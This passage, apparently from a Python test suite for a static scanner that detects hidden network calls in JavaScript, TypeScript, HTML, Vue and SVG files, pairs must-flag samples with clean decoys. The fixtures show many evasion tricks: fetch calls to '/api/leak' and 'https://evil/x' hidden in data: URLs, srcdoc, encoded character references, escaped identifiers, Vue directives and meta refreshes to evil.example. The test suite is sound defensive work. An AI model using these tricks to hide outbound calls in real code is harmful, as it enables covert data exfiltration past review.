                for stale in ("src/a.js", "src/a.mjs"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, "#!/usr/bin/env node `\nfetch('/api/leak');\n// `\n", "fetch")
        for stale in ("src/a.js", "src/a.mjs"):
            (self.repo / stale).unlink(missing_ok=True)
        # Clean decoy: a call spelled in the hashbang line itself is a comment.
        self.assertEqual(self.clean("src/a.js", "#!/usr/bin/env node fetch(u)\nconst a = 1;\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_data_documents_only_in_url_attributes(self):
        # Codex on #33 (839cda8): a data: URL document loads only from an attribute the browser
        # follows as a URL; in title or data-* it is text.
        for source in ['<p title="data:text/html,%3Cscript%3Efetch(url)%3C/script%3E">Example</p>',
                       "<div data-doc='data:text/html,<script>fetch(u)</script>'>x</div>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        for source in ['<iframe src="data:text/html,%3Cscript%3Efetch(url)%3C/script%3E"></iframe>',
                       "<object data='data:image/svg+xml,<svg><script>fetch(u)</script></svg>'></object>",
                       '<embed src="data:text/html,<script>fetch(u)</script>">']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()

    def test_block_comment_line_break_ends_a_jump(self):
        # Codex on #33 (617eb5b): a block comment holding a line terminator counts as a line
        # break, so "break /*\n*/ outer / 2" ends at "break" and "outer / 2" divides.
        for sep in ("\n", "\r", "\u2028"):
            with self.subTest(sep=repr(sep)):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", f"let outer = 8; outer: while (true) {{ break /*{sep}*/ outer / 2; }} fetch(\"/api/leak\"); outer / 2;\n", "fetch")
        # Must-flag kept: a one-line comment keeps the label on the break's line.
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.js", "outer: for (;;) { break /* x */ outer\n/'/.test(s); } fetch(u); /'/;\n", "fetch")
        (self.repo / "src/a.js").unlink()

    def test_vue_directive_values_with_complex_dynamic_names(self):
        # Codex on #33 (9fb766b): a directive whose dynamic argument is an expression
        # (:[key+suffix], v-bind:[a.b], #[x||y]) still has its value bound and run.
        for source in ['<template><div :[key+suffix]="fetch(url)"></div></template>',
                       "<template><div v-bind:[a.b]='fetch(u)'></div></template>",
                       '<template><Comp #[x||y]="{ v = fetch(u) }">a</Comp></template>']:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        # Clean decoy: such a directive with an inert value.
        (self.repo / "src/c.vue").unlink()
        self.assertEqual(self.clean("src/c.vue", '<template><div :[key+suffix]="value"></div></template>\n'), 1)
        (self.repo / "src/c.vue").unlink()

    def test_class_expression_with_parenthesized_heritage(self):
        # Codex on #33 (7f9fac9): "class extends (Object) {}" ends in ")" before its body, but it
        # is a class: in expression position its body ends an expression, so "/" divides.
        for source in ["const C = class extends (Object) {} / 2; fetch('/api/leak'); const D = class extends (Object) {} / 2;",
                       "x = class Y extends mix(A, B) {} / 2; fetch(u); x = class extends f() {} / 2;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Must-flag kept: a class declaration with such heritage is a statement, so a regex follows.
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.js", "class Z extends (Object) {} /'/.test(s); fetch(u); /'/;\n", "fetch")
        (self.repo / "src/a.js").unlink()

    def test_vue_dynamic_event_shorthand(self):
        # Codex on #33 (63eefc7): @[event]="..." binds a handler like v-on:[event], so its value
        # runs when the event fires.
        for source in ['<template><button @[event]="fetch(url)">Go</button></template>',
                       "<template><button @[a+b].prevent='fetch(u)'>Go</button></template>",
                       '<template><button v-on="{ click: () => fetch(u) }">Go</button></template>']:
            with self.subTest(source=source):
                (self.repo / "src/c.vue").unlink(missing_ok=True)
                self.flags("src/c.vue", source + "\n", "fetch")
        (self.repo / "src/c.vue").unlink()
        self.assertEqual(self.clean("src/c.vue", '<template><button @[event]="go()">Go</button></template>\n'), 1)
        (self.repo / "src/c.vue").unlink()

    def test_svg_files_parse_as_xml_without_a_declaration(self):
        # Codex on #33 (63eefc7): an .svg file is XML whether or not it starts with "<?xml", so a
        # prefixed root is foreign content and its script's character references are decoded.
        for source in ['<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:script>f&#101;tch("/api/leak")</s:script></s:svg>',
                       '<svg xmlns="http://www.w3.org/2000/svg"><textarea><script>f&#x65;tch(u)</script></textarea></svg>']:
            with self.subTest(source=source):
                (self.repo / "src/i.svg").unlink(missing_ok=True)
                self.flags("src/i.svg", source + "\n", "fetch")
        (self.repo / "src/i.svg").unlink()
        self.assertEqual(self.clean("src/i.svg", '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:script>go()</s:script></s:svg>\n'), 1)
        (self.repo / "src/i.svg").unlink()

    def test_division_after_generic_type_assertion(self):
        # Codex on #33 (337fe11): in "n as Exclude<number, string> / 2" the ">" closes a type
        # argument, so the "/" divides; read as an operator, the slashes paired as a regex.
        for source in ["let n = 8; n as Exclude<number, string> / 2; fetch('/api/leak'); n as Exclude<number, string> / 2;",
                       "x satisfies Map<string, Array<number>> / 2; fetch(u); y as ns.Box<T> / 2;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.ts").unlink(missing_ok=True)
                self.flags("src/a.ts", source + "\n", "fetch")
        # Must-flag kept: after a comparison ">", a regex still starts.
        (self.repo / "src/a.ts").unlink()
        self.flags("src/a.ts", "if (a > /'/.test(s)) fetch(u); /'/;\n", "fetch")
        (self.repo / "src/a.ts").unlink()

    def test_xml_data_documents_decode_script_references(self):
        # Codex on #33 (522f728): an XHTML or SVG data: document is parsed as XML, where a script's
        # character references are decoded, so f&#101;tch runs as fetch.
        from urllib.parse import quote
        for mime, doc in [("application/xhtml+xml", '<html xmlns="http://www.w3.org/1999/xhtml"><script>f&#101;tch("https://example.com/leak")</script></html>'),
                          ("image/svg+xml", '<s:svg xmlns:s="http://www.w3.org/2000/svg"><s:script>f&#x65;tch(u)</s:script></s:svg>')]:
            with self.subTest(mime=mime):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", f'<iframe src="data:{mime},{quote(doc)}"></iframe>\n', "fetch")
        (self.repo / "src/i.html").unlink()
        self.assertEqual(self.clean("src/i.html", '<iframe src="data:application/xhtml+xml,' + quote('<html xmlns="http://www.w3.org/1999/xhtml"><script>go()</script></html>') + '"></iframe>\n'), 1)
        (self.repo / "src/i.html").unlink()

    def test_image_data_documents_do_not_run(self):
        # Codex on #33 (522f728): an SVG loaded as an image (img, picture source, SVG image or use,
        # video poster) never runs its scripts; frames, objects and embeds still do.
        from urllib.parse import quote
        svg = quote('<svg xmlns="http://www.w3.org/2000/svg"><script>fetch(url)</script></svg>')
        for source in [f'<img src="data:image/svg+xml,{svg}">', f'<picture><source src="data:image/svg+xml,{svg}"></picture>',
                       f'<svg><image href="data:image/svg+xml,{svg}"/><use href="data:image/svg+xml,{svg}#a"/></svg>',
                       f'<link rel="icon" href="data:image/svg+xml,{svg}">', f'<input type="image" src="data:image/svg+xml,{svg}">']:
            with self.subTest(source=source[:40]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        for source in [f'<iframe src="data:image/svg+xml,{svg}"></iframe>', f'<object data="data:image/svg+xml,{svg}"></object>',
                       f'<embed src="data:image/svg+xml,{svg}">',
                       f'<form><input type="submit" formaction="data:text/html,{quote("<script>fetch(u)</script>")}"></form>']:
            with self.subTest(source=source[:40]):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()

    def test_block_after_asi_terminated_return(self):
        # Codex on #33 (c0b3bba): a line break after return ends it, so "{}" on the next line is a
        # block and the "/" after it starts a regex.
        for source in ['function run(){ return\n {} /\'/.test("x"); } fetch("/api/leak"); /\'/.test("x"); run();',
                       "function* g(){ yield\n{} /'/; } fetch(u); /'/;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: an object returned on the same line divides.
        (self.repo / "src/a.js").unlink()
        self.assertEqual(self.clean("src/a.js", "function f(){ return {} / 2 / 1; }\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_unicode_identifiers_are_not_keywords(self):
        # Codex on #33 (df8047c): "éif" and "ÿreturn" are identifiers, not if and return, so the
        # "/" after their calls or values divides.
        for source in ["function éif() { return 8; } éif() / 2; fetch('/api/leak'); éif() / 2;",
                       "const ÿreturn = 8; ÿreturn / 2; fetch(u); ÿreturn / 2;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Must-flag kept: a real keyword after a Unicode identifier statement.
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.js", "é = 1; if (é) /'/.test(s); fetch(u); /'/;\n", "fetch")
        (self.repo / "src/a.js").unlink()

    def test_identifier_continuation_marks(self):
        # Codex on #33 (91886f2): a combining mark (U+0301), a connector (U+203F) or a joiner
        # (U+200D) continues a JavaScript identifier, so "a\u0301if" is not if and "/" divides.
        for name in ["a\u0301if", "x\u203freturn", "x\u200dwhile"]:
            source = f"function {name}() {{ return 8; }} {name}() / 2; fetch('/api/leak'); {name}() / 2;"
            with self.subTest(name=name):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: a real if (its condition ending in a mark) before a regex holding the call.
        (self.repo / "src/a.js").unlink(missing_ok=True)
        self.assertEqual(self.clean("src/a.js", "if (a\u0301) /fetch(u)/.test(s);\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_identifier_continuation_in_heads(self):
        # Codex on #33 (e7dac17): a function or class name may continue through a combining mark
        # or a joiner, so "function a\u0301() {}" is a function expression and "/" divides.
        for source in ["const f = function a\u0301(){} / 2; fetch('/api/leak'); const g = function a\u0301(){} / 2;",
                       "const f = function x\u200d(){} / 2; fetch(u); const g = function x\u200d(){} / 2;",
                       "class B\u0301 extends f().C\u0301 {} /'/.test(s); fetch(u); /'/.test(s);"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: a function declaration named with a mark is a statement, so "/" starts a
        # regex holding the call.
        (self.repo / "src/a.js").unlink(missing_ok=True)
        self.assertEqual(self.clean("src/a.js", "function a\u0301() {} /fetch(u)/.test(s);\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_global_this_fetch_with_balanced_heritage(self):
        # Codex on #33 (37d1afb): braces inside the superclass expression still leave a class
        # head, so the outer class's computed key runs in the enclosing scope.
        for source in ["<script>class C extends (class {}) { [this.fetch('/api/leak')]() {} }</script>",
                       "<script>class C extends mix({a: 1}).B { [this.fetch(u)]() {} }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoy: the same class's method body keeps the instance this.
        (self.repo / "src/i.html").unlink(missing_ok=True)
        self.assertEqual(self.clean("src/i.html", "<script>class C extends (class {}) { m() { this.fetch(u); } }</script>\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_global_this_fetch_after_semicolon_free_field(self):
        # Codex on #33 (a7229af): a line break ends a field whose next line can't continue it, so
        # the computed key after it runs in the enclosing scope.
        for source in ["<script>class C { x = y++\n [this.fetch('/api/leak')]() {} }</script>",
                       "<script>class C { x = y\n static [this.fetch(u)]() {} }</script>",
                       "<script>class C { x = 'a'\n get [this.fetch(u)]() {} }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoys: an initializer that continues on the next line keeps the instance this.
        for source in ["<script>class C { x = y\n  .z(this.fetch(u)) }</script>",
                       "<script>class C { x = a ||\n  this.fetch(u) }</script>",
                       "<script>class C { x = await\n  this.fetch(u) }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_postfix_field_continued_by_a_binary_operator_keeps_instance_this(self):
        # Codex on #33 (8b5b6ed): after y++ a line starting with a binary operator continues the
        # initializer, so the array after "+" is an operand and this.fetch is the instance's.
        for source in ["<script>class C { x = y++\n + [this.fetch('/api/leak')]; fetch(u) { return 1; } }</script>",
                       "<script>class C { x = y--\n || [this.fetch(u)]; fetch(u) { return 1; } }</script>",
                       "<script>class C { x = y++\n , [this.fetch(u)]; fetch(u) { return 1; } }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        # Must-flag: "++", "?." and "[" can't follow y++, so the field ends at the line break.
        for source in ["<script>class C { x = y++\n ++[this.fetch(u)]() {} }</script>",
                       "<script>class C { x = y++\n [this.fetch(u)]() {} }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()

    def test_network_names_end_at_identifier_characters(self):
        # Codex on #33 (37d1afb): a combining mark or a joiner continues an identifier, so
        # "a\u0301fetch" and "x\u200dWebSocket" are other names (clean decoys).
        for source in ["const a\u0301fetch = () => 42; a\u0301fetch();",
                       "const x\u200dfetch = 1; x\u200dfetch;",
                       "const x\u200dWebSocket = 1; new x\u200dWebSocket();",
                       "<script>const a\u0301this = api; a\u0301this.fetch(u);</script>"]:
            name = "src/i.html" if source.startswith("<") else "src/a.js"
            with self.subTest(source=source):
                (self.repo / name).unlink(missing_ok=True)
                self.assertEqual(self.clean(name, source + "\n"), 1)
                (self.repo / name).unlink()
        # Must-flag: whitespace, even a no-break space, still ends a name.
        (self.repo / "src/a.js").unlink(missing_ok=True)
        self.flags("src/a.js", "x =\u00a0fetch('/api/leak');\n", "fetch")
        (self.repo / "src/a.js").unlink()

    def test_unicode_names_in_function_heads_and_jsx(self):
        # Codex on #33 (69599ca): "function é() {}" is a function expression whose body ends an
        # expression, so "/" divides; JSX elements may have Unicode names too (<Été>).
        (self.repo / "src/a.js").unlink(missing_ok=True)
        self.flags("src/a.js", "const f = function é(){} / 2; fetch('/api/leak'); const g = function é(){} / 2;\n", "fetch")
        (self.repo / "src/a.js").unlink()
        self.flags("src/a.jsx", "const x = <Été>Don't {fetch(url)} until it's ready</Été>;\n", "fetch")
        (self.repo / "src/a.jsx").unlink()
        self.assertEqual(self.clean("src/a.jsx", "const x = <Été>fetch(url) isn't run</Été>;\n"), 1)
        (self.repo / "src/a.jsx").unlink()

    def test_class_heritage_with_nested_arguments(self):
        # Codex on #33 (7d69bf1): an object literal (or any balanced brackets) in the superclass
        # call keeps the head a class head, so the class expression's body ends an expression.
        for source in ["function base(){return Object} const C = class extends base({}) {} / 2; fetch('/api/leak'); const D = class extends base({}) {} / 2;",
                       "x = class Y extends mix({a: [1]})(f(() => {})) {} / 2; fetch(u); x = class extends g({}) {} / 2;"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        (self.repo / "src/a.js").unlink()

    def test_class_heritage_with_member_chains(self):
        # Codex on #33 (b8fb43a): a superclass reached through a call and a member (base().Ctor,
        # mix(A)[0], f()?.B) keeps the head a class head, so a declaration's body is a statement.
        for source in ["function base(){return {Ctor:Object}} class C extends base().Ctor {} /'/.test('x'); fetch('/api/leak'); /'/.test('x');",
                       "class D extends mix(A)[0] {} /'/.test(s); fetch(u); /'/.test(s);",
                       "class E extends f()?.B.C {} /'/.test(s); fetch(u); /'/.test(s);"]:
            with self.subTest(source=source):
                (self.repo / "src/a.js").unlink(missing_ok=True)
                self.flags("src/a.js", source + "\n", "fetch")
        # Clean decoy: a class expression with such a heritage ends an expression, so "/" divides
        # and the call sits in a string.
        (self.repo / "src/a.js").unlink(missing_ok=True)
        self.assertEqual(self.clean("src/a.js", "x = class extends b().C {} /'/; fetch(u); '/ 1;\n"), 1)
        (self.repo / "src/a.js").unlink()

    def test_global_this_fetch_in_classic_scripts(self):
        # Codex on #33 (7d69bf1): top-level "this" in a classic script is the global object, so
        # this.fetch(...) is the global fetch, also in a block or an object literal.
        for source in ["<script>this.fetch('/api/leak');</script>",
                       "<script>if (ok) { this?.fetch(u); }</script>",
                       "<script>const o = { r: this.fetch(u) };</script>",
                       "<script>const g = () => { this.fetch(u); };</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoys: a module's top-level this, and this inside a function, method or class
        # (an arrow function keeps the enclosing this, so it is must-flag above).
        for source in ['<script type="module">this.fetch(u);</script>',
                       "<script>function f(){ return this.fetch(u); }</script>",
                       "<script>class S { load(){ this.fetch(u); } }</script>",
                       "<script>const o = { m() { this.fetch(u); } };</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_global_this_fetch_in_classic_script_sources(self):
        # Codex on #33 (0e67e12): a classic script whose source is a data: URL runs the payload as
        # a classic script, so its top-level this.fetch(...) is the global fetch too.
        for source in ["<script src=\"data:text/javascript,this.fetch('/api/leak')\"></script>",
                       "<svg><script href=\"data:,this.fetch(u)\"/></svg>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoys: a module source, and this inside a function in a classic source.
        for source in ['<script type="module" src="data:text/javascript,this.fetch(u)"></script>',
                       '<script src="data:text/javascript,function f(){ return this.fetch(u); }"></script>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_global_this_fetch_in_computed_class_keys(self):
        # Codex on #33 (9c7df6a): a class's computed member keys run in the enclosing scope, so a
        # top-level class's [this.fetch(...)] key calls the global fetch.
        for source in ["<script>class C { [this.fetch('/api/leak')]() {} }</script>",
                       "<script>class C { static [this?.fetch(u)] = 1; }</script>",
                       "<script>class C { x = 1; get [(() => { return this.fetch(u); })()]() {} }</script>",
                       "<script>class C { m() {} [this.fetch(u)]; }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        # Clean decoys: field initializers, method parameters, static blocks and method bodies use
        # the class or instance this, also inside brackets.
        for source in ["<script>class C { x = [this.fetch(u)]; }</script>",
                       "<script>class C { static y = this.fetch(u); }</script>",
                       "<script>class C { m(a = [this.fetch(u)]) {} }</script>",
                       "<script>class C { static { this.fetch(u); } }</script>",
                       "<script>class C { [k]() { this.fetch(u); } }</script>",
                       "<script>function f() { class C { [this.fetch(u)]() {} } }</script>"]:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        (self.repo / "src/i.html").unlink()

    def test_meta_refresh_targets(self):
        # Codex security review on #33 (dfdafe5): a refresh to another origin is a navigation.
        for source in ['<meta http-equiv="refresh" content="0;url=https://evil.example/x">',
                       "<meta content='5; URL = \"//evil.example/x\"' http-equiv=Refresh>",
                       '<meta http-equiv="refresh" content=".5,https://evil.example/x">',
                       '<meta http-equiv="&#114;efresh" content="0;url=https&#58;//evil.example/x">',
                       '<meta http-equiv="refresh" content="0 url=\'HTTPS://evil.example\'">']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "absolute-url evil.example")
        (self.repo / "src/i.html").unlink()
        # Codex on #33 (b6e734a): tabs and line breaks in the target are dropped by the URL parser.
        for source in ['<meta http-equiv="refresh" content="0;url=h&#9;ttps://evil.example/x">',
                       '<meta http-equiv="refresh" content="0;url=https:/&#10;/evil.example/x">']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "absolute-url evil.example")
        (self.repo / "src/i.html").unlink()
        self.config["allow"] = [{"path": "src/i.html", "match": "absolute-url cdn.example.com", "reason": "mirror"}]
        self.assertEqual(self.clean("src/i.html", '<meta http-equiv="refresh" content="0;url=https://cdn.&#9;example.com/x">\n'), 1)
        (self.repo / "src/i.html").unlink()
        self.config["allow"] = []
        for source in ['<meta http-equiv="refresh" content="30">', '<meta http-equiv="refresh" content="0;url=/next.html">',
                       '<meta name="description" content="0;url=https://evil.example/x">']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.assertEqual(self.clean("src/i.html", source + "\n"), 1)
        import time
        start = time.monotonic()
        kit._meta_refresh_urls('<meta http-equiv=refresh content="' + "1" * 50000 + 'x' + " " * 50000 + '">')
        self.assertLess(time.monotonic() - start, 0.5)

    def test_script_tags_in_values_and_jsx_text(self):
        # Codex on #33 (59fd21c): "<script>" inside another tag's attribute value is no element, and
        # JSX text in a .jsx/.tsx file is text.
        for rel, source in [("src/i.html", '<div title="<script>fetch(url)</script>">x</div>'),
                            ("src/c.jsx", "const App = () => <p>fetch(url)</p>;"),
                            ("src/c.tsx", "export const A = () => <p>new WebSocket(u) and fetch(x)</p>;"),
                            ("src/c.jsx", "const A = () => <div>{ok && <p>Don't fetch(u) here, it's text</p>}</div>;")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.jsx", "src/c.tsx"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)
        for stale in ("src/i.html", "src/c.jsx", "src/c.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        # Still found: a real script after such a value; a JSX expression; code after a TS generic
        # arrow in .tsx (<T,> and <T extends U> are type parameters, not tags).
        for rel, source in [("src/i.html", '<div title="<script>">x</div><script>fetch(u)</script>'),
                            ("src/c.jsx", "const App = () => <p>{fetch(url)}</p>;"),
                            ("src/c.tsx", "const f = <T,>(x: T) => fetch(x);"),
                            ("src/c.tsx", "const g = <T extends object>(x: T) => fetch(x);"),
                            ("src/c.tsx", "const h = (<T,>(x: T) => x);\nfetch(u);"),
                            # Codex on #33 (2367ade): a defaulted or const type parameter, and JSX
                            # nested in an expression container.
                            ("src/c.tsx", "const load = <T = unknown>(x: T) => fetch(String(x));"),
                            ("src/c.tsx", "const k = <const T,>(x: T) => fetch(x);"),
                            ("src/c.jsx", "const App = () => <div>{ok && <p>Don't <button onClick={() => fetch(url)}>Load</button> until it's ready</p>}</div>;"),
                            ("src/c.js", "const App = () => <div>{ok && <p>Don't <button onClick={() => fetch(url)}>Load</button> until it's ready</p>}</div>;"),
                            ("src/c.jsx", "const A = () => <ul>{xs.map(x => <li key={x}>It's {x} <a onClick={() => go(x)}>y</a> isn't {fetch(x)}</li>)}</ul>;")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/c.jsx", "src/c.tsx", "src/c.js"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")

    def test_end_tags_with_attributes_or_slash(self):
        # Codex on #33 (28c4a20): an end tag ends at "</script" plus whitespace, "/" or ">", and
        # runs to its ">"; anything after it is a new element.
        for source in ['<script type="text/plain">demo</script data-x><script>fetch(url)</script>',
                       '<script type="text/plain">demo</script/><script>fetch(url)</script>',
                       '<textarea>x</textarea data-y><button onclick="fetch(u)">b</button>',
                       '<style>a{}</STYLE x><script>fetch(u)</script>']:
            with self.subTest(source=source):
                (self.repo / "src/i.html").unlink(missing_ok=True)
                self.flags("src/i.html", source + "\n", "fetch")
        (self.repo / "src/i.html").unlink()
        self.assertEqual(self.clean("src/i.html", '<script type="text/plain">fetch(u)</scripts></script data-x>\n'), 1)

    def test_srcdoc_escaped_callees_and_vue_dynamic_arguments(self):
        # Codex security review on #33 (2367ade).
        for rel, source, what in [("src/i.html", "<iframe srcdoc=\"<script>fetch('https://evil/x')</script>\"></iframe>", "fetch"),
                                  ("src/i.html", "<iframe srcdoc='&lt;script&gt;fetch(u)&lt;/script&gt;'></iframe>", "fetch"),
                                  ("src/i.html", "<iframe srcdoc=\"<iframe srcdoc='<b onclick=fetch(u)>x</b>'></iframe>\"></iframe>", "fetch"),
                                  ("src/app.js", "f\\u0065tch('https://evil/x');", "escaped identifier"),
                                  ("src/app.ts", "fetch!('https://evil/x');", "fetch"),
                                  ("src/app.ts", "fetch<Response>('https://evil/x');", "fetch"),
                                  ("src/app.ts", "(fetch as any)('https://evil/x');", "fetch"),
                                  ("src/app.js", "const f = window.fetch; f(u);", "fetch"),
                                  ("src/c.vue", '<template><div :[fetch(url)]="value"></div></template>', "fetch"),
                                  ("src/c.vue", '<template><div v-bind:[fetch(u)]="v" @[new WebSocket(u)]="h"></div></template>', "fetch")]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/app.js", "src/app.ts", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", what)
        for stale in ("src/i.html", "src/app.js", "src/app.ts", "src/c.vue"):
            (self.repo / stale).unlink(missing_ok=True)
        # Still clean: srcdoc text, other names containing "fetch", a method named fetch on an object.
        for rel, source in [("src/i.html", "<iframe srcdoc=\"<p>fetch(u) is text</p>\"></iframe>"),
                            ("src/app.js", "const fetchData = cache.fetch(key); refetch();"),
                            ("src/c.vue", '<template><div :[attrName]="value"></div></template>')]:
            with self.subTest(source=source):
                for stale in ("src/i.html", "src/app.js", "src/c.vue"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.assertEqual(self.clean(rel, source + "\n"), 1)

    def test_jsx_starts_only_in_code(self):
        # Codex on #33 (66dfd15): a "<p>" in a comment or string opens no element, so it can't
        # blank the code after it.
        for rel, source in [("src/c.jsx", "// Example: return <p>\nfetch(url);"),
                            ("src/c.tsx", "/* (<p> */\nfetch(url);"),
                            ("src/c.jsx", "const s = '(<p>';\nfetch(url);"),
                            ("src/c.jsx", "const t = `(<p>`;\nfetch(url);"),
                            ("src/c.jsx", "const A = () => <p>Don't</p>; const B = () => <p>it's {fetch(u)}</p>;")]:
            with self.subTest(source=source):
                for stale in ("src/c.jsx", "src/c.tsx"):
                    (self.repo / stale).unlink(missing_ok=True)
                self.flags(rel, source + "\n", "fetch")
        for stale in ("src/c.jsx", "src/c.tsx"):
            (self.repo / stale).unlink(missing_ok=True)
        # Codex on #33 (75f06d5): JSX after any keyword that starts an expression.
        for source in ["export default <p>Don't <button onClick={() => fetch(url)}>Load</button> until it's ready</p>;",
                       "function* g() { yield <p>Don't <b onClick={() => fetch(u)}>x</b> it's</p>; }",
                       "async function h() { const x = await <p>Don't {fetch(u)} it's</p>; }",
                       "switch (k) { case 1: throw <p>Don't {fetch(u)} it's</p>; }",
                       # Codex on #33 (96d60fe): comments between the keyword and the element.
                       "function A() { return /* layout */ <p>Don't <button onClick={() => fetch(url)}>Load</button> until it's ready</p>; }",
                       "function A() { return ( // note\n <p>Don't {fetch(u)} it's</p>); }",
                       "const A = () => /* a */ /* b */ <p>Don't {fetch(u)} it's</p>;"]:
            with self.subTest(source=source[:30]):
                (self.repo / "src/c.jsx").unlink(missing_ok=True)
                self.flags("src/c.jsx", source + "\n", "fetch")
        (self.repo / "src/c.jsx").unlink()
        self.assertEqual(self.clean("src/c.jsx", "// a <p> note\nconst A = () => <p>fetch(url) is text</p>;\n"), 1)
        (self.repo / "src/c.jsx").unlink()
        self.assertEqual(self.clean("src/c.jsx", "const A = () => /* c */ <p>fetch(url) is text</p>; const ok = a<b;\n"), 1)
        import time
        start = time.monotonic()
        kit._offline_web('"\\' * 40000, False, False, None, True)
        self.assertLess(time.monotonic() - start, 2.0)

    def test_many_slashes_and_deep_jsx(self):
        # The JS scanner no longer rebuilds all the code scanned so far at every "/" (many
        # slashes were quadratic), and JSX nested past any real component fails closed quickly.
        # Measured as growth, not a fixed time, so a slow CI runner doesn't fail it: four times
        # the input must cost well under the sixteen times a quadratic scan would.
        import time
        def cost(run):
            start = time.monotonic()
            run()
            return time.monotonic() - start
        small = cost(lambda: kit.code_only("a/" * 5000 + "x = (a)/(b)/" * 750, False))
        large = cost(lambda: kit.code_only("a/" * 20000 + "x = (a)/(b)/" * 3000, False))
        self.assertLess(large, 8 * small + 0.5)
        small = cost(lambda: kit._offline_web("(<a>{" * 1250 + "}</a>)" * 1250, False, False, None, True))
        large = cost(lambda: kit._offline_web("(<a>{" * 5000 + "}</a>)" * 5000, False, False, None, True))
        self.assertLess(large, 8 * small + 0.5)
        found = kit._offline_web("(<a>{" * 5000 + "}</a>)" * 5000, False, False, None, True)
        self.assertIn("JSX nested too deeply to read (fails closed)", found)

    def test_unclosed_markup_stays_linear(self):
        # A file of unclosed opening tags is read in linear time (each "<script type=" was
        # rescanned to the end of the file before).
        import time
        for evil in ["<script type=" * 20000, '<script a="' * 20000, "<textarea" * 20000, "<style x=" * 20000]:
            for framework in (None, "vue", "svelte"):
                with self.subTest(evil=evil[:12], framework=framework):
                    start = time.monotonic()
                    kit._offline_web(evil, False, True, framework)
                    self.assertLess(time.monotonic() - start, 2.0)

    def test_import_patterns_do_not_backtrack(self):
        # CodeQL on #33 (b5ca078): comment and whitespace runs between import/from and a string
        # must scan in linear time.
        import time
